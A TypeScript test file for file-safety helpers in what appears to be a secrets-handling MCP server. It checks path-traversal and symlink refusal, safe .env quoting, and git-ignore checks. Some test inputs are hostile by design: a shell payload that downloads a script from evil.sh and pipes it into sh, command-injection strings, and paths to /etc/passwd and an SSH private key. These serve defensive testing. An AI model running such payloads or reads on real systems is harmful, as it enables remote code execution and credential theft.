import { execFileSync } from 'node:child_process';
import { mkdir, mkdtemp, readFile, realpath, rm, stat, symlink, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

import { afterEach, beforeEach, describe, expect, test } from 'vitest';

import {
	assertDestinationName,
	assertGitSafe,
	assertSafeRoot,
	formatEnvValue,
	readEnvVar,
	readSourceFile,
	resolveInRoot,
	upsertEnvVar,
	writeSecretFile
} from './fs-safe';

let root: string;
let outside: string;

beforeEach(async () => {
	root = await realpath(await mkdtemp(join(tmpdir(), 'scrt-mcp-root-')));
	outside = await realpath(await mkdtemp(join(tmpdir(), 'scrt-mcp-outside-')));
});

afterEach(async () => {
	await rm(root, { recursive: true, force: true });
	await rm(outside, { recursive: true, force: true });
});

describe('resolveInRoot', () => {
	test('resolves a relative path inside the root', async () => {
		expect(await resolveInRoot(root, '.env')).toBe(join(root, '.env'));
		expect(await resolveInRoot(root, 'config/./secrets.txt')).toBe(
			join(root, 'config', 'secrets.txt')
		);
	});

	test('accepts an absolute path inside the root', async () => {
		expect(await resolveInRoot(root, join(root, '.env'))).toBe(join(root, '.env'));
	});

	test.each(['../escape.txt', 'a/../../escape.txt', '/etc/passwd', '~/.ssh/id_rsa', ''])(
		'refuses %j',
		async (path) => {
			await expect(resolveInRoot(root, path)).rejects.toThrow();
		}
	);

	test('refuses a sibling directory whose name starts with the root', async () => {
		// The classic prefix bug (CVE-2025-53110): "/tmp/root-evil" starts with "/tmp/root".
		await mkdir(`${root}-evil`, { recursive: true });
		try {
			await expect(resolveInRoot(root, `${root}-evil/x`)).rejects.toThrow();
		} finally {
			await rm(`${root}-evil`, { recursive: true, force: true });
		}
	});

	test('refuses a path through a symlinked directory that leaves the root', async () => {
		await symlink(outside, join(root, 'link'));
		await expect(resolveInRoot(root, 'link/secret.txt')).rejects.toThrow(/outside/i);
	});

	test('refuses a target that is itself a symlink', async () => {
		await writeFile(join(outside, 'target'), 'x');
		await symlink(join(outside, 'target'), join(root, 'innocent.txt'));
		await expect(resolveInRoot(root, 'innocent.txt')).rejects.toThrow(/symlink/i);
	});

	test.each(['.git/config', '.git/hooks/pre-commit', 'sub/.git/HEAD', '.GIT/config', '.Git/HEAD'])(
		'refuses git internals: %s',
		async (path) => {
			await expect(resolveInRoot(root, path)).rejects.toThrow(/\.git/);
		}
	);
});

describe('formatEnvValue', () => {
	test('single-quotes plain values so nothing is expanded', () => {
		expect(formatEnvValue('p@ss $HOME w0rd')).toBe(`'p@ss $HOME w0rd'`);
	});

	test('double-quotes values with single quotes or newlines', () => {
		expect(formatEnvValue(`it's`)).toBe(`"it's"`);
		expect(formatEnvValue('line1\nline2')).toBe('"line1\\nline2"');
	});

	test('refuses shell expansion inside double quotes (a sourced .env would run it)', () => {
		expect(() => formatEnvValue(`x'$(curl evil.sh|sh)`)).toThrow();
		expect(() => formatEnvValue("x'`id`")).toThrow();
		expect(() => formatEnvValue('a\n$HOME')).toThrow();
		// Single quotes are literal in shells and dotenv: $ is harmless there.
		expect(formatEnvValue('$(id)')).toBe(`'$(id)'`);
	});

	test('refuses values that no quoting represents safely', () => {
		expect(() => formatEnvValue(`it's "quoted"`)).toThrow();
		expect(() => formatEnvValue('a\nb"c')).toThrow();
		expect(() => formatEnvValue('back\\slash\nnewline')).toThrow();
		expect(() => formatEnvValue('nul\0byte')).toThrow();
	});
});

describe('upsertEnvVar / readEnvVar', () => {
	test('creates the file with owner-only permissions', async () => {
		const path = join(root, '.env');
		await upsertEnvVar(path, 'API_KEY', 'abc123');

		expect(await readFile(path, 'utf8')).toBe(`API_KEY='abc123'\n`);
		expect((await stat(path)).mode & 0o777).toBe(0o600);
	});

	test('replaces an existing key and keeps every other line', async () => {
		const path = join(root, '.env');
		await writeFile(path, '# comment\nOTHER=1\nAPI_KEY=old\nexport LAST="x"\n');

		await upsertEnvVar(path, 'API_KEY', 'new');

		expect(await readFile(path, 'utf8')).toBe(
			`# comment\nOTHER=1\nAPI_KEY='new'\nexport LAST="x"\n`
		);
	});

	test('replaces the last assignment of a key, the one dotenv reads', async () => {
		const path = join(root, '.env');
		await writeFile(path, 'API_KEY=first\nOTHER=1\nAPI_KEY=second\n');

		await upsertEnvVar(path, 'API_KEY', 'new');

		expect(await readEnvVar(path, 'API_KEY')).toBe('new');
		expect(await readFile(path, 'utf8')).toBe(`API_KEY=first\nOTHER=1\nAPI_KEY='new'\n`);
	});

	test('refuses a quoted value that is not closed on its line', async () => {
		const path = join(root, '.env');
		// dotenv reads this as a multi-line value: returning the first line would share
		// only part of it.
		await writeFile(path, 'KEY="-----BEGIN KEY-----\nabc\n-----END KEY-----"\nSINGLE=\'open\n');

		await expect(readEnvVar(path, 'KEY')).rejects.toThrow(/not closed/);
		await expect(readEnvVar(path, 'SINGLE')).rejects.toThrow(/not closed/);
	});

	test('cannot be tricked into writing an extra variable through the value', async () => {
		const path = join(root, '.env');
		await upsertEnvVar(path, 'TOKEN', 'x\nINJECTED=1');

		expect(await readEnvVar(path, 'INJECTED')).toBeNull();
		expect(await readEnvVar(path, 'TOKEN')).toBe('x\nINJECTED=1');
	});

	test.each(['lower-case', '1STARTS_WITH_DIGIT', 'HAS SPACE', 'A=B', ''])(
		'refuses the key %j',
		async (key) => {
			await expect(upsertEnvVar(join(root, '.env'), key, 'v')).rejects.toThrow();
		}
	);

	test('reads unquoted, quoted and exported values', async () => {
		const path = join(root, '.env');
		await writeFile(
			path,
			`A=plain # comment\nB='single'\nexport C="dou\\nble"\nD=\n# E=commented\n`
		);
		expect(await readEnvVar(path, 'A')).toBe('plain');
		expect(await readEnvVar(path, 'B')).toBe('single');
		expect(await readEnvVar(path, 'C')).toBe('dou\nble');
		expect(await readEnvVar(path, 'D')).toBe('');
		expect(await readEnvVar(path, 'E')).toBeNull();
	});
});

describe('writeSecretFile', () => {
	test('writes atomically with owner-only permissions', async () => {
		const path = join(root, 'secret.txt');
		await writeSecretFile(path, 'value');
		expect(await readFile(path, 'utf8')).toBe('value');
		expect((await stat(path)).mode & 0o777).toBe(0o600);
	});

	test('refuses to replace an existing file unless asked to', async () => {
		const path = join(root, 'secret.txt');
		await writeFile(path, 'keep');
		await expect(writeSecretFile(path, 'value')).rejects.toThrow(/exists/);
		expect(await readFile(path, 'utf8')).toBe('keep');

		await writeSecretFile(path, 'value', { overwrite: true });
		expect(await readFile(path, 'utf8')).toBe('value');
	});
});

describe('readSourceFile', () => {
	test('reads a small regular file', async () => {
		await writeFile(join(root, 'key.pem'), 'PEM');
		expect(await readSourceFile(join(root, 'key.pem'))).toBe('PEM');
	});

	test('refuses large files', async () => {
		await writeFile(join(root, 'big.bin'), Buffer.alloc(200_000));
		await expect(readSourceFile(join(root, 'big.bin'))).rejects.toThrow(/large/);
	});
});

describe('assertGitSafe', () => {
	const git = (...args: string[]) => execFileSync('git', args, { cwd: root, stdio: 'pipe' });

	beforeEach(() => {
		git('init', '-q');
		git('config', 'user.email', 'test@example.test');
		git('config', 'user.name', 'Test');
	});

	test('accepts an ignored file', async () => {
		await writeFile(join(root, '.gitignore'), '.env\n');
		await expect(assertGitSafe(join(root, '.env'))).resolves.toBeUndefined();
	});

	test('refuses a file git would pick up', async () => {
		await expect(assertGitSafe(join(root, '.env'))).rejects.toThrow(/gitignore/);
	});

	test('refuses a tracked file even if it is ignored now', async () => {
		await writeFile(join(root, '.env'), 'A=1\n');
		git('add', '.env');
		git('commit', '-qm', 'oops');
		await writeFile(join(root, '.gitignore'), '.env\n');

		await expect(assertGitSafe(join(root, '.env'))).rejects.toThrow(/tracked/);
	});

	test('accepts any path outside a git repository', async () => {
		await expect(assertGitSafe(join(outside, '.env'))).resolves.toBeUndefined();
	});
});

describe('assertSafeRoot', () => {
	test('accepts a project folder', () => {
		expect(() => assertSafeRoot('/Users/anna/projects/app', '/Users/anna')).not.toThrow();
	});

	test('compares with the real path of the home folder', async () => {
		// The root arrives as a real path; a home reached through a symlink must match it.
		const linkedHome = join(outside, 'home-link');
		await symlink(root, linkedHome);
		expect(() => assertSafeRoot(root, linkedHome)).toThrow(/SCRT_LINK_MCP_ROOT/);
	});

	test.each(['/', '/Users/anna', '/Users', 'C:\\'])('refuses %s', (path) => {
		expect(() => assertSafeRoot(path, '/Users/anna')).toThrow(/SCRT_LINK_MCP_ROOT/);
	});
});

describe('assertDestinationName', () => {
	test.each([
		'.env',
		'.env.local',
		'config/.env.production',
		'certs/server.pem',
		'keys/id.key',
		'secrets/db-password',
		'.secrets/token.txt',
		'app.p12'
	])('accepts %s', (path) => {
		expect(() => assertDestinationName(path)).not.toThrow();
	});

	test.each([
		'node_modules/vite/bin/vite.js',
		'node_modules/.env',
		'dist/index.js',
		'.npmrc',
		'package.json',
		'src/app.ts',
		'secrets/../src/app.ts',
		'.zshrc'
	])('refuses %s', (path) => {
		expect(() => assertDestinationName(path)).toThrow();
	});
});
